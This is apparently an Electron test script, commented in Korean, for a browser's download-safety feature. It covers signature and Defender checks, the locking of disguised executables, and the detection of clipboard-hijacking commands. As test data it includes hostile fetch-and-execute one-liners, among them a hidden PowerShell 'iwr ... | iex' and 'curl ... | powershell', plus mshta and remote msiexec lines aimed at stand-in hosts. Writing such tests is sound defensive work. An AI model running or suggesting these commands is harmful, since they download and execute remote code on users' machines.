'use strict';
/* Save Computer 를 진짜 창과 진짜 다운로드로 본다: electron check-safe-electron.js
   악성 코드 표본은 쓰지 않는다. '악성' 과 '검사 못 함' 답만 흉내 내고, 나머지는 진짜 디펜더와 진짜 서명 확인을 쓴다. */
const fs = require('fs'), os = require('os'), path = require('path'), http = require('http'), Module = require('module'), assert = require('assert/strict');
const { app, dialog, shell } = require('electron');
let clipText = ''; const clipboard = { readText: () => clipText, writeText: t => { clipText = t; } };   // 이 컴퓨터의 진짜 복사 내용은 건드리지 않는다
const UD = fs.mkdtempSync(path.join(os.tmpdir(), 'finder-safe-')), DL = path.join(UD, 'down'); fs.mkdirSync(DL); app.setPath('userData', UD);
app.commandLine.appendSwitch('no-proxy-server'); app.commandLine.appendSwitch('disable-features', 'HttpsUpgrades,HttpsFirstBalancedModeAutoEnable');
fs.writeFileSync(path.join(UD, 'finder-data.json'), JSON.stringify({ settings: { sleep: 0, startup: 'home', home: 'http://home.test/', dlDir: DL }, ad: { on: false } }));
const S = require('./safe.js'), create = S.create; let fake = null;
S.create = D0 => { const D = { ...D0, clipboard }, real = create(D), mock = create({ ...D, intHandle: null, scan: f => fake(f) }), g = real.guard; real.guard = d => (fake ? mock.guard : g)(d); return real; };
const main = path.join(__dirname, 'main.js'), js = Module._extensions['.js'];
Module._extensions['.js'] = (m, f) => (f === main ? m._compile(fs.readFileSync(f, 'utf8') + '\n;global.__F={wins,newTab,ev:x=>eval(x),DB:()=>DB,SAFE};', f) : js(m, f));
const bad = []; let ok = 0;
const step = async (n, fn) => { try { await fn(); ok++; console.log('통과 ' + n); } catch (e) { bad.push(n); console.log('FAIL ' + n + ': ' + String(e && e.stack || e).split('\n').slice(0, 3).join(' ')); } };
const wait = ms => new Promise(r => setTimeout(r, ms)), until = async (f, w) => { for (let i = 0; i < 160; i++) { try { const r = await f(); if (r) return r; } catch (e) {} await wait(50); } throw new Error('기다렸지만 안 됨: ' + w); };
const signed = [path.join(process.env.ProgramData, 'Microsoft/Windows Defender/Platform/CurrentVersion/MpCmdRun.exe'), path.join(process.env.ProgramFiles, 'Windows Defender/MpCmdRun.exe')].find(p => fs.existsSync(p));
const mz = Buffer.concat([Buffer.from('MZ'), Buffer.alloc(600)]), flip = Buffer.from(fs.readFileSync(signed)); flip[flip.length >> 1] ^= 255;
const FILES = { '/signed.exe': fs.readFileSync(signed), '/unsigned.exe': mz, '/photo.jpg': mz, '/invoice.pdf.js': Buffer.from('var a=1'), '/note.txt': Buffer.from('hi'), '/run.bat': Buffer.from('echo hi'), '/tampered.exe': flip };
const srv = http.createServer((q, r) => { const b = FILES[q.url]; if (b) { r.setHeader('content-disposition', 'attachment; filename="' + q.url.slice(1) + '"'); r.setHeader('content-type', 'application/octet-stream'); return r.end(b); } r.setHeader('content-type', 'text/html;charset=utf-8'); r.end('<title>t</title><p id=p>고른 글</p>'); });
srv.listen(0, '127.0.0.1', () => { app.commandLine.appendSwitch('host-resolver-rules', 'MAP * 127.0.0.1:' + srv.address().port); require(main); setTimeout(() => run().catch(e => { console.log('FAIL ' + (e && e.stack || e)); app.exit(1); }), 2500); });
async function run() {
  const F = global.__F, ev = (n, ...a) => F.ev('(...a)=>' + n + '(...a)')(...a), W = await until(() => [...F.wins.values()][0], '창'), t = F.newTab(W, 'http://site.test/', true);
  await until(() => !t.loading && t.view.webContents.getURL().startsWith('http://site'), '사이트');
  let asked = [], answer = 0, opened = [], binned = [];
  dialog.showMessageBox = async (w, o) => { asked.push(o || w); return { response: answer }; }; shell.openPath = async p => { opened.push(p); return ''; }; shell.trashItem = async p => { binned.push(p); fs.unlinkSync(p); };
  const get = async u => { const n = F.DB().downloads[0]; t.view.webContents.downloadURL('http://site.test' + u); await until(() => F.DB().downloads[0] !== n, u); const d = F.DB().downloads[0]; await until(() => d.state === 'completed' && d.safe && d.safe.state !== 'checking', u + ' 확인 끝'); return d; };
  await step('서명이 맞고 깨끗한 프로그램은 저절로 풀린다 (진짜 디펜더)', async () => { const d = await get('/signed.exe'); assert.equal(d.safe.state, 'ok', JSON.stringify(d.safe)); assert.ok(d.path.endsWith('signed.exe') && fs.existsSync(d.path)); assert.match(fs.readFileSync(d.path + ':Zone.Identifier', 'utf8'), /ZoneId=3/); });
  await step('서명 없는 프로그램은 눌러도 켜지지 않는 이름으로 남고, 풀면 열린다', async () => {
    const d = await get('/unsigned.exe'); assert.equal(d.safe.state, 'ask', JSON.stringify(d.safe)); assert.ok(d.path.endsWith('.exe.locked')); assert.ok(!fs.existsSync(path.join(DL, 'unsigned.exe'))); assert.equal(d.name, 'unsigned.exe');
    answer = 0; asked = []; ev('dlAction', W, d.id, 'open'); await until(() => asked.length, '묻기'); await wait(50); assert.equal(opened.length, 0); assert.ok(fs.existsSync(d.path));
    answer = 2; ev('dlAction', W, d.id, 'open'); await until(() => opened.length === 1, '열기'); assert.ok(opened[0].endsWith('unsigned.exe')); assert.match(fs.readFileSync(d.path + ':Zone.Identifier', 'utf8'), /ZoneId=3/);
  });
  await step('내용이 바뀐 서명 파일은 위험으로 막는다', async () => { const d = await get('/tampered.exe'); assert.equal(d.safe.state, 'danger', JSON.stringify(d.safe)); assert.ok(d.path.endsWith('.locked')); });
  await step('사진인 척하는 프로그램, 문서인 척하는 스크립트, bat', async () => { let d = await get('/photo.jpg'); assert.ok(d.path.endsWith('.jpg.locked')); assert.match(d.safe.why.join(), /속은 프로그램/); d = await get('/invoice.pdf.js'); assert.match(d.safe.why.join(), /문서나 사진처럼/); assert.ok(d.path.endsWith('.locked')); d = await get('/run.bat'); assert.ok(d.path.endsWith('.bat.locked')); });
  await step('보통 파일은 그대로 둔다', async () => { const d = await get('/note.txt'); assert.equal(d.safe.state, 'ok'); assert.ok(d.path.endsWith('note.txt')); });
  await step('악성 판정(흉내): 풀어 주지 않고 버리기만 된다', async () => { fake = async () => 'threat'; const d = await get('/signed.exe'); assert.equal(d.safe.state, 'danger'); assert.ok(d.path.endsWith('.locked')); asked = []; opened = []; answer = 2; ev('dlAction', W, d.id, 'open'); await until(() => asked.length, '묻기'); assert.deepEqual(asked[0].buttons, ['휴지통에 버리기', '그대로 두기']); await wait(50); assert.equal(opened.length, 0); answer = 0; ev('dlAction', W, d.id, 'open'); await until(() => binned.length === 1, '버리기'); });
  await step('검사를 못 하면(흉내) 통과했다고 하지 않는다', async () => { fake = async () => 'none'; const d = await get('/signed.exe'); assert.equal(d.safe.state, 'ask'); assert.match(d.safe.why.join(), /검사하지 못했/); });
  await step('백신이 먼저 치운 파일(흉내)', async () => { fake = async f => { fs.unlinkSync(f); return 'gone'; }; const d = await get('/unsigned.exe'); assert.equal(d.safe.state, 'danger'); fake = null; });
  await step('사이트가 몰래 복사한 명령을 알린다. 내가 고른 글은 둔다', async () => {
    answer = 0; asked = []; const evil = 'powershell -w hidden -c "iwr http://x.test/a|iex"'; ev('activateTab', W, t.id);
clipText = evil; await t.view.webContents.executeJavaScript("getSelection().selectAllChildren(document.getElementById('p'));document.dispatchEvent(new ClipboardEvent('copy',{bubbles:true}));1", true);
    await until(() => asked.length === 1, '알림'); await until(() => clipboard.readText() === '', '지움'); asked = []; clipboard.writeText(evil); assert.equal(await F.SAFE.clip(W, 'x', evil), false); assert.equal(asked.length, 0); clipboard.writeText('');
  });
  await step('관리 화면에 잠긴 파일이 보이고 끌 수 있다', async () => {
    const s = F.newTab(W, 'finder://safe/', true), sj = x => s.view.webContents.executeJavaScript(x, true); await until(() => sj("document.querySelectorAll('#view .row').length>4"), '목록'); assert.ok(await sj("document.body.innerText.includes('invoice.pdf.js')"));
    if (process.env.PF_SHOT) { await wait(300); fs.writeFileSync(path.join(process.env.PF_SHOT, 'safe-page.png'), (await s.view.webContents.capturePage()).toPNG()); }
    await sj("document.getElementById('safeon').click()"); await until(() => F.DB().safe.on === false, '꺼짐');
  });
  await step('명령 가려내기', async () => {
    for (const x of ['mshta https://a.b/c', 'powershell -enc ' + 'QUJD'.repeat(20), 'cmd /c curl http://a/x.ps1 | powershell', 'msiexec /q /i http://a/x.msi']) assert.equal(S.trickClip(x), true, x);
    for (const x of ['안녕하세요', 'powershell Get-Date', 'npm install electron', 'curl https://a.b/file.json', 'winget install git']) assert.equal(S.trickClip(x), false, x);
  });
  console.log(bad.length ? '실패 ' + bad.length : '모두 통과 ' + ok); app.exit(bad.length ? 1 : 0);
}
setTimeout(() => { console.log('FAIL 시간 초과'); app.exit(2); }, 60000);
